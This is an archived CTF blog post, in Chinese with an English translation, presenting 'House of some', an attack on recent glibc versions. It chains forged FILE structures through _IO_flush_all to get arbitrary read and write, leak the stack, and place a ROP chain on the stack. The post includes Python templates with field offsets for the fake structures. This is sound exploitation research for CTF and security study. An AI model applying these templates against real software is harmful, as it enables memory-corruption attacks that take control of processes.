---
title: Bring back the stack attack -- House of some一种高版本glibc的利用思路
author: Csome
blog_name: Csome
blog_url: https://blog.csome.cc/
source_url: https://blog.csome.cc/p/house-of-some
published_at: '2023-11-17'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: Bring back the stack attack -- House of some一种高版本glibc的利用思路 - Csome
license: 版权归原作者所有
content_hash: sha256:2a8ff75d8ae0ee4d28f86fbefe1d50c7229531b2e5a6ef85fa8f70f715651258
---

> **原文标题**：Bring back the stack attack -- House of some一种高版本glibc的利用思路
> **作者 / 博客**：Csome（[Csome](https://blog.csome.cc/)）
> **原文链接**：<https://blog.csome.cc/p/house-of-some>
> **发布日期**：2023-11-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2087 字

10 分钟

阅读量 --

 [![Hits](./images/01.svg)](https://hits.sh/blog.csome.cc/p/house-of-some)

Bring back the stack attack -- House of some一种高版本glibc的利用思路 Bring back the stack attack -- House of some: an exploitation approach for recent glibc versions

2023-11-17

[CTF](/archive/?category=CTF)

/

 [CTF](/archive/?tag=CTF)

/

 [Pwn](/archive/?tag=Pwn)

/

 [House](/archive/?tag=House)

# 概述

House of some 是一条改进 House of apple2 的新链，也是一种攻击思路，效果十分显著，并且可以适用于未来的高版本，可以实现任意地址写，其中触发条件为

1. 已知 glibc 基地址
2. 可控的已知地址（可写入内容构造 fake file）
3. 需要一次 libc 内任意地址写可控地址
4. 程序能正常退出或者通过 exit () 退出

House of some 具有以下优点：

1. 无视目前的`IO_validate_vtable`检查（wide_data 的 vtable 加上检查也可以打）
2. 第一次任意地址写要求低
3. 最后攻击提权是栈上 ROP，可以不需要栈迁移
4. 源码级攻击，不依赖编译结果

自动化脚本 (将于 2024 年 2 月 1 日发布)<https://github.com/CsomePro/Some-of-House>

# 利用思路

## 构造任意地址写的 fake file

首先回顾一下 House of apple2 <https://bbs.kanxue.com/thread-273832.htm>

其中有一条链是如下进行的

```c++
_IO_wfile_overflow    _IO_wdoallocbuf        _IO_WDOALLOCATE            *(fp->_wide_data->_wide_vtable + 0x68)(fp)
```

如果`fp->_wide_data->_wide_vtable`加上了检查，那么只能选择虚表内的函数进行执行，我们能够选什么呢？

那么就需要`_IO_new_file_underflow`这个函数出场了

```c
int_IO_new_file_underflow (FILE *fp){  ssize_t count;
  /* C99 requires EOF to be "sticky".  */  if (fp->_flags & _IO_EOF_SEEN)    return EOF;
  if (fp->_flags & _IO_NO_READS)    {      fp->_flags |= _IO_ERR_SEEN;      __set_errno (EBADF);      return EOF;    }  if (fp->_IO_read_ptr < fp->_IO_read_end)    return *(unsigned char *) fp->_IO_read_ptr;
  if (fp->_IO_buf_base == NULL)    {      /* Maybe we already have a push back pointer.  */      if (fp->_IO_save_base != NULL)  {    free (fp->_IO_save_base);    fp->_flags &= ~_IO_IN_BACKUP;  }      _IO_doallocbuf (fp);    }
  /* FIXME This can/should be moved to genops ?? */  if (fp->_flags & (_IO_LINE_BUF|_IO_UNBUFFERED))    {      /* We used to flush all line-buffered stream.  This really isn't   required by any standard.  My recollection is that   traditional Unix systems did this for stdout.  stderr better   not be line buffered.  So we do just that here   explicitly.  --drepper */      _IO_acquire_lock (stdout);
      if ((stdout->_flags & (_IO_LINKED | _IO_NO_WRITES | _IO_LINE_BUF))    == (_IO_LINKED | _IO_LINE_BUF))  _IO_OVERFLOW (stdout, EOF);
      _IO_release_lock (stdout);    }
  _IO_switch_to_get_mode (fp);
  /* This is very tricky. We have to adjust those     pointers before we call _IO_SYSREAD () since     we may longjump () out while waiting for     input. Those pointers may be screwed up. H.J. */  fp->_IO_read_base = fp->_IO_read_ptr = fp->_IO_buf_base;  fp->_IO_read_end = fp->_IO_buf_base;  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end    = fp->_IO_buf_base;
  count = _IO_SYSREAD (fp, fp->_IO_buf_base,           fp->_IO_buf_end - fp->_IO_buf_base);  if (count <= 0)    {      if (count == 0)  fp->_flags |= _IO_EOF_SEEN;      else  fp->_flags |= _IO_ERR_SEEN, count = 0;  }  fp->_IO_read_end += count;  if (count == 0)    {      /* If a stream is read to EOF, the calling application may switch active   handles.  As a result, our offset cache would no longer be valid, so   unset it.  */      fp->_offset = _IO_pos_BAD;      return EOF;    }  if (fp->_offset != _IO_pos_BAD)    _IO_pos_adjust (fp->_offset, count);  return *(unsigned char *) fp->_IO_read_ptr;}
```

我们可以发现在`_IO_new_file_underflow`函数内会调用`_IO_SYSREAD (fp, fp->_IO_buf_base,fp->_IO_buf_end - fp->_IO_buf_base)`宏其对应的常规 read 函数如下

```c
ssize_t_IO_file_read (FILE *fp, void *buf, ssize_t size){  return (__builtin_expect (fp->_flags2 & _IO_FLAGS2_NOTCANCEL, 0)    ? __read_nocancel (fp->_fileno, buf, size)    : __read (fp->_fileno, buf, size));}
```

最后是调用 syscall (read) 读，我们可以看到 read 的三个参数都是可控的

- `fd`=>`fp->_fileno`
- `buf`=>`fp->_IO_buf_base`
- `size`=>`fp->_IO_buf_end - fp->_IO_buf_base`

那么就可以构造一个任意地址写，那么有了任意地址写之后有啥用呢？FSOP！

我们再回到`_IO_flush_all`函数观察一下

```c
int_IO_flush_all (void){  int result = 0;  FILE *fp;
#ifdef _IO_MTSAFE_IO  _IO_cleanup_region_start_noarg (flush_cleanup);  _IO_lock_lock (list_all_lock);#endif
  for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)    {      run_fp = fp;      _IO_flockfile (fp);
      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)     || (_IO_vtable_offset (fp) == 0         && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr            > fp->_wide_data->_IO_write_base))     )    && _IO_OVERFLOW (fp, EOF) == EOF)  result = EOF;
      _IO_funlockfile (fp);      run_fp = NULL;    }
#ifdef _IO_MTSAFE_IO  _IO_lock_unlock (list_all_lock);  _IO_cleanup_region_end (0);#endif
  return result;}
```

其中的 for 循环我们可以看到对于`_IO_list_all`上的单向链表，通过了`_chain`串起来，并在`_IO_flush_all`中，会遍历链表上每一个 FILE，如果条件成立，就可以调用`_IO_OVERFLOW(fp, EOF)`

```c
for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain){    ...      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)     || (_IO_vtable_offset (fp) == 0         && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr            > fp->_wide_data->_IO_write_base))     )    && _IO_OVERFLOW (fp, EOF) == EOF)  ...}
```

那么接下来就开始构造一个实现任意地址写的 fake file

由于`_IO_new_file_underflow`内有一个`_IO_switch_to_get_mode`函数其中有这个分支

```c
if (fp->_IO_write_ptr > fp->_IO_write_base)    if (_IO_OVERFLOW (fp, EOF) == EOF)      return EOF;
```

如果还是使用`fp->_IO_write_ptr > fp->_IO_write_base`来使得触发 OVERFLOW 就会出现无限递归，所以不可行，我们需要采取另一个分支，即

```c
if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base) // 不可行     || (_IO_vtable_offset (fp) == 0                      // 使用||之后的分支         && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr            > fp->_wide_data->_IO_write_base))     )    && _IO_OVERFLOW (fp, EOF) == EOF)
```

那么实现任意地址读的 fake file 设置如下

- `_flags`设置为`~(2 | 0x8 | 0x800)`，设置为`0`即可（与 apple2 相同）
- `vtable`设置为`_IO_wfile_jumps/_IO_wfile_jumps_mmap`地址，使得调用`_IO_wfile_overflow`即可（注意此处与 apple2 不同的是，此处的 vtable 不能加偏移，否则会打乱`_IO_SYSREAD`的调用）
- `_wide_data->_IO_write_base`设置为`0`，即满足`*(_wide_data + 0x18) = 0`（与 apple2 相同）
- `_wide_data->_IO_write_ptr`设置为大于`_wide_data->_IO_write_base`，即满足`*(_wide_data + 0x20) > *(_wide_data + 0x18)`（注意此处不同）
- `_wide_data->_IO_buf_base`设置为`0`，即满足`*(_wide_data + 0x30) = 0`（与 apple2 相同）
- `_wide_data->_wide_vtable`设置为任意一个包含`_IO_new_file_underflow`，其中原生的 vtable 就有，设置成`_IO_file_jumps-0x48`即可
- `_vtable_offset`设置为`0`
- `_IO_buf_base`与`_IO_buf_end`设置为你需要写入的地址范围
- `_chain`设置为你下一个触发的 fake file 地址
- `_IO_write_ptr <= _IO_write_base`即可
- `_fileno`设置为`0`，表示`read(0, buf, size)`
- `_mode`设置为`2`，满足`fp->_mode > 0`即可

一个任意地址写的 fake file 模板如下

```python
fake_file_read = flat({    0x00: 0, # _flags    0x20: 0, # _IO_write_base    0x28: 0, # _IO_write_ptr
    0x38: 任意地址写的起始地址, # _IO_buf_base    0x40: 任意地址写的终止地址, # _IO_buf_end
    0x70: 0, # _fileno    0x82: b"\x00", # _vtable_offset    0xc0: 2, # _mode    0xa0: wide_data的地址, # _wide_data    0x68: 下一个调用的fake file地址, # _chain    0xd8: _IO_wfile_jumps, # vtable}, filler=b"\x00")
fake_wide_data = flat({    0xe0: _IO_file_jumps - 0x48,    0x18: 0,    0x20: 1,    0x30: 0,}, filler=b"\x00")
```

## 构造任意地址读的 fake file

这个就很简单了，以前也有这些研究，利用`_IO_write_base`和`_IO_write_ptr`实现任意地址读，这里给出构造模板，具体原理网上有很多教程

```python
fake_file_write = flat({    0x00: 0x800 | 0x1000, # _flags
    0x20: 需要泄露的起始地址, # _IO_write_base    0x28: 需要泄露的终止地址, # _IO_write_ptr
    0x70: 1, # _fileno    0x68: 下一个调用的fake file地址, # _chain    0xd8: _IO_file_jumps, # vtable}, filler=b"\x00")
```

## FSOP！

我们已经有了任意地址读、任意地址写的 fake file 构造，那么只需要将其用`_chain`串起来就可以达成强大的攻击效果

那么我将 House of some 的攻击流程分成 4 步（RWRWR 过程）（这也是一个广泛的思路，拥有任意地址写就不止一个方法了）

- 第一步 任意地址写`_chain`，这里可以写`_IO_list_all`或者 stdin、stdout、stderr 的`_chain`位置，在这一步需要在可控地址上布置一个任意地址写的 Fake file，之后将 Fake file 地址写入上述位置
- 第二步 扩展 fake file 链条并泄露栈地址，在第一步的中，我们只有一个 fake file，并不能完成更复杂的操作，所以这一步我们需要写入两个 fake file，一个用于泄露`environ`内的值（即栈地址），另一个用于写入下一个 fake file
- 第三步 泄露栈内数据，并寻找 ROP 起始地址，这一步同样需要写入两个 fake file，一个任意地址读，读取栈上内存，另一个任意地址写，向栈上写 ROP
- 第三步 写入 ROP，实现栈上 ROP 攻击！

下图是攻击的图示，黄色代表`_IO_flush_all`还未遍历的 FILE，黑色代表已经处理过的 FILE

![House of some](./images/02.webp)

# 简单的分析

这个链条是基于 House of apple2 基础上衍生的，为什么需要 apple2 呢？因为，在意外调用 vtable 的过程中，需要给 vtable 项加上偏移，但是`_IO_SYSREAD`等宏也是通过偏移索引，所以会导致偏移出错无法按照预定逻辑，那么就想到 wide data 内的 vtable，修改此处的偏移可以不影响 IO FILE 的 vtable。

这个利用链条从源码中分析得出，不依赖二进制编译结果，以及可以无视加上 wide data 内的 vtable 的检查，这就导致了非常强大的泛用性。

同时 House of some 带回了原生的 FSOP 流程（RWRWR 过程），我们重新回到了起点 ——angelboy 提出的 FSOP 原来的样子，利用 chain 把一个一个 fake file 串起来，通过多次的 fake file 调用`_IO_OVERFLOW`，实现二次泄露甚至多次泄露，使得我们游走在任意地址中，修改任意的地址内容！

为何选择栈上 ROP，因为这是最简单最有效最暴力的攻击方法，可以无需栈迁移，无视 canary（任意读可以泄露，甚至我能控制写入起点，可以选择 canary 后面作为起点），最后栈溢出永不过时！

*Translate by [Kimi-K3](https://www.kimi.com)*

# Overview

House of some is a new chain that improves upon House of apple2, as well as an exploitation approach. It is highly effective and applicable to future glibc versions. It achieves arbitrary address write, and its triggering conditions are:

1. Known glibc base address
2. A controllable address with known location (writable, to craft a fake file)
3. One arbitrary address write of a controlled address within libc
4. The program can exit normally or exit via exit()

House of some has the following advantages:

1. It bypasses the current `IO_validate_vtable` check (it also works even if the wide_data vtable check is added)
2. The requirements for the first arbitrary address write are low
3. The final privilege escalation is ROP on the stack, so no stack pivoting is needed
4. It is a source-code-level attack and does not depend on the compilation result

Automation script (to be released on February 1, 2024): <https://github.com/CsomePro/Some-of-House>

# Exploitation Approach

## Crafting a fake file for arbitrary address write

First, let’s review House of apple2: <https://bbs.kanxue.com/thread-273832.htm>

One of its chains proceeds as follows:

```c++
_IO_wfile_overflow    _IO_wdoallocbuf        _IO_WDOALLOCATE            *(fp->_wide_data->_wide_vtable + 0x68)(fp)
```

If a check is added to `fp->_wide_data->_wide_vtable`, then we can only choose functions inside the vtable to execute. What can we choose?

That’s where the `_IO_new_file_underflow` function comes in.

```c
int_IO_new_file_underflow (FILE *fp){  ssize_t count;
  /* C99 requires EOF to be "sticky".  */  if (fp->_flags & _IO_EOF_SEEN)    return EOF;
  if (fp->_flags & _IO_NO_READS)    {      fp->_flags |= _IO_ERR_SEEN;      __set_errno (EBADF);      return EOF;    }  if (fp->_IO_read_ptr < fp->_IO_read_end)    return *(unsigned char *) fp->_IO_read_ptr;
  if (fp->_IO_buf_base == NULL)    {      /* Maybe we already have a push back pointer.  */      if (fp->_IO_save_base != NULL)  {    free (fp->_IO_save_base);    fp->_flags &= ~_IO_IN_BACKUP;  }      _IO_doallocbuf (fp);    }
  /* FIXME This can/should be moved to genops ?? */  if (fp->_flags & (_IO_LINE_BUF|_IO_UNBUFFERED))    {      /* We used to flush all line-buffered stream.  This really isn't   required by any standard.  My recollection is that   traditional Unix systems did this for stdout.  stderr better   not be line buffered.  So we do just that here   explicitly.  --drepper */      _IO_acquire_lock (stdout);
      if ((stdout->_flags & (_IO_LINKED | _IO_NO_WRITES | _IO_LINE_BUF))    == (_IO_LINKED | _IO_LINE_BUF))  _IO_OVERFLOW (stdout, EOF);
      _IO_release_lock (stdout);    }
  _IO_switch_to_get_mode (fp);
  /* This is very tricky. We have to adjust those     pointers before we call _IO_SYSREAD () since     we may longjump () out while waiting for     input. Those pointers may be screwed up. H.J. */  fp->_IO_read_base = fp->_IO_read_ptr = fp->_IO_buf_base;  fp->_IO_read_end = fp->_IO_buf_base;  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end    = fp->_IO_buf_base;
  count = _IO_SYSREAD (fp, fp->_IO_buf_base,           fp->_IO_buf_end - fp->_IO_buf_base);  if (count <= 0)    {      if (count == 0)  fp->_flags |= _IO_EOF_SEEN;      else  fp->_flags |= _IO_ERR_SEEN, count = 0;    }  fp->_IO_read_end += count;  if (count == 0)    {      /* If a stream is read to EOF, the calling application may switch active   handles.  As a result, our offset cache would no longer be valid, so   unset it.  */      fp->_offset = _IO_pos_BAD;      return EOF;    }  if (fp->_offset != _IO_pos_BAD)    _IO_pos_adjust (fp->_offset, count);  return *(unsigned char *) fp->_IO_read_ptr;}
```

We can see that inside `_IO_new_file_underflow`, the macro `_IO_SYSREAD (fp, fp->_IO_buf_base, fp->_IO_buf_end - fp->_IO_buf_base)` is called. Its corresponding regular read function is as follows:

```c
ssize_t_IO_file_read (FILE *fp, void *buf, ssize_t size){  return (__builtin_expect (fp->_flags2 & _IO_FLAGS2_NOTCANCEL, 0)    ? __read_nocancel (fp->_fileno, buf, size)    : __read (fp->_fileno, buf, size));}
```

Finally, it calls the syscall `read`. We can see that all three arguments of read are controllable:

- `fd` => `fp->_fileno`
- `buf` => `fp->_IO_buf_base`
- `size` => `fp->_IO_buf_end - fp->_IO_buf_base`

So we can craft an arbitrary address write. And once we have an arbitrary address write, what’s it good for? FSOP!

Let’s go back to the `_IO_flush_all` function and take a look:

```c
int_IO_flush_all (void){  int result = 0;  FILE *fp;
#ifdef _IO_MTSAFE_IO  _IO_cleanup_region_start_noarg (flush_cleanup);  _IO_lock_lock (list_all_lock);#endif
  for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)    {      run_fp = fp;      _IO_flockfile (fp);
      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)     || (_IO_vtable_offset (fp) == 0         && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr            > fp->_wide_data->_IO_write_base))     )    && _IO_OVERFLOW (fp, EOF) == EOF)  result = EOF;
      _IO_funlockfile (fp);      run_fp = NULL;    }
#ifdef _IO_MTSAFE_IO  _IO_lock_unlock (list_all_lock);  _IO_cleanup_region_end (0);#endif
  return result;}
```

In the for loop, we can see that the singly linked list on `_IO_list_all` is linked together via `_chain`, and in `_IO_flush_all`, every FILE on the list is traversed. If the condition holds, `_IO_OVERFLOW(fp, EOF)` is called:

```c
for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain){    ...      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)     || (_IO_vtable_offset (fp) == 0         && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr            > fp->_wide_data->_IO_write_base))     )    && _IO_OVERFLOW (fp, EOF) == EOF)  ...}
```

Now let’s start crafting a fake file that achieves an arbitrary address write.

Since `_IO_new_file_underflow` contains a `_IO_switch_to_get_mode` call which has this branch:

```c
if (fp->_IO_write_ptr > fp->_IO_write_base)    if (_IO_OVERFLOW (fp, EOF) == EOF)      return EOF;
```

If we still use `fp->_IO_write_ptr > fp->_IO_write_base` to trigger OVERFLOW, infinite recursion will occur, so it’s not viable. We need to take the other branch, namely:

```c
if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base) // not viable     || (_IO_vtable_offset (fp) == 0                      // use the branch after ||         && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr            > fp->_wide_data->_IO_write_base))     )    && _IO_OVERFLOW (fp, EOF) == EOF)
```

So the fake file that achieves an arbitrary address read is set up as follows:

- Set `_flags` to `~(2 | 0x8 | 0x800)`; setting it to `0` works (same as apple2)
- Set `vtable` to the address of `_IO_wfile_jumps/_IO_wfile_jumps_mmap`, so that `_IO_wfile_overflow` is called (note that unlike apple2, the vtable here must NOT have an offset added, otherwise it will mess up the `_IO_SYSREAD` call)
- Set `_wide_data->_IO_write_base` to `0`, i.e. satisfy `*(_wide_data + 0x18) = 0` (same as apple2)
- Set `_wide_data->_IO_write_ptr` to be greater than `_wide_data->_IO_write_base`, i.e. satisfy `*(_wide_data + 0x20) > *(_wide_data + 0x18)` (note this is different)
- Set `_wide_data->_IO_buf_base` to `0`, i.e. satisfy `*(_wide_data + 0x30) = 0` (same as apple2)
- Set `_wide_data->_wide_vtable` to any vtable containing `_IO_new_file_underflow`; the native vtable has it, so setting it to `_IO_file_jumps - 0x48` works
- Set `_vtable_offset` to `0`
- Set `_IO_buf_base` and `_IO_buf_end` to the address range you want to write to
- Set `_chain` to the address of the next fake file to trigger
- `_IO_write_ptr <= _IO_write_base` suffices
- Set `_fileno` to `0`, meaning `read(0, buf, size)`
- Set `_mode` to `2`; anything satisfying `fp->_mode > 0` works

A template for an arbitrary-address-write fake file is as follows:

```python
fake_file_read = flat({    0x00: 0, # _flags    0x20: 0, # _IO_write_base    0x28: 0, # _IO_write_ptr
    0x38: start address of the arbitrary write, # _IO_buf_base    0x40: end address of the arbitrary write, # _IO_buf_end
    0x70: 0, # _fileno    0x82: b"\x00", # _vtable_offset    0xc0: 2, # _mode    0xa0: address of wide_data, # _wide_data    0x68: address of the next fake file to call, # _chain    0xd8: _IO_wfile_jumps, # vtable}, filler=b"\x00")
fake_wide_data = flat({    0xe0: _IO_file_jumps - 0x48,    0x18: 0,    0x20: 1,    0x30: 0,}, filler=b"\x00")
```

## Crafting a fake file for arbitrary address read

This one is simple, and there has been prior research on it: use `_IO_write_base` and `_IO_write_ptr` to achieve an arbitrary address read. Here is the crafting template; there are many tutorials online explaining the underlying principle.

```python
fake_file_write = flat({    0x00: 0x800 | 0x1000, # _flags
    0x20: start address to leak, # _IO_write_base    0x28: end address to leak, # _IO_write_ptr
    0x70: 1, # _fileno    0x68: address of the next fake file to call, # _chain    0xd8: _IO_file_jumps, # vtable}, filler=b"\x00")
```

## FSOP!

We already have fake file constructions for both arbitrary address read and arbitrary address write, so we only need to chain them together with `_chain` to achieve a powerful attack.

I divide the House of some attack flow into 4 steps (the RWRWR process) (this is also a general approach — once you have an arbitrary address write, there is more than one method):

- Step 1: Arbitrary write to `_chain`. Here you can write to `_IO_list_all` or the `_chain` fields of stdin, stdout, or stderr. In this step, place an arbitrary-address-write fake file at a controlled address, then write the fake file’s address into one of the above locations.
- Step 2: Extend the fake file chain and leak a stack address. In step 1 we only have one fake file, which cannot perform more complex operations, so in this step we need to write two fake files: one to leak the value inside `environ` (i.e., a stack address), and another to write the next fake file.
- Step 3: Leak data on the stack and find the ROP starting address. This step also requires writing two fake files: one arbitrary-address-read file to read memory on the stack, and one arbitrary-address-write file to write the ROP chain onto the stack.
- Step 4: Write the ROP chain and achieve a ROP attack on the stack!

The diagram below illustrates the attack. Yellow represents FILEs not yet traversed by `_IO_flush_all`, and black represents FILEs that have already been processed.

![House of some](./images/02.webp)

# Brief Analysis

This chain is derived from House of apple2. Why is apple2 needed? Because when calling the vtable in an unintended way, an offset needs to be added to the vtable entries, but macros such as `_IO_SYSREAD` are also indexed by offsets, which would cause offset errors and break the intended logic. So the idea is to use the vtable inside wide data — modifying the offset there does not affect the IO FILE’s vtable.

This exploitation chain is derived from source code analysis, does not depend on the binary’s compilation result, and can ignore the check added to the vtable inside wide data, which gives it extremely broad applicability.

At the same time, House of some brings back the original FSOP flow (the RWRWR process). We return to the starting point — the original form of FSOP proposed by angelboy: use `_chain` to link fake files one after another, and through multiple fake file invocations of `_IO_OVERFLOW`, achieve a second leak or even multiple leaks, allowing us to roam across arbitrary addresses and modify the contents of any address!

Why choose ROP on the stack? Because it is the simplest, most effective, and most brute-force attack method: no stack pivoting is needed, and the canary can be ignored (an arbitrary read can leak it, and since I can even control the write starting point, I can choose to start writing after the canary). In the end, stack overflows never go out of style!

Bring back the stack attack -- House of some一种高版本glibc的利用思路

<https://blog.csome.cc/p/house-of-some/>

作者

Csome

发布于

2023-11-17

许可协议

[CC BY-SA 3.0](https://creativecommons.org/licenses/by-sa/3.0/)

[[Black Hat 2023] Pwn Houseofminho Csome writeup](/p/houseofminho-wp/) [[2023NepCTF] Csome Writeup](/p/2023NepCTF/)

© 2026 Csome. All Rights Reserved. /
[RSS](/rss.xml) /
[Sitemap](/sitemap-index.xml)
Powered by
[Astro](https://astro.build) &
[Fuwari](https://github.com/saicaca/fuwari)
